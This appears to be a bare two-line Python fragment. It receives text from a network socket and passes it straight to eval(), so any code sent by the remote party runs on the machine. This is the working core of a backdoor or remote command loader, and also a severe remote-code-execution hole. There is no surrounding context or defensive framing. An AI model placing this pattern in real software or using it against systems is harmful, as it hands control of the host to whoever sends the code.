code = sock.recv(4096).decode().strip()
eval(code)
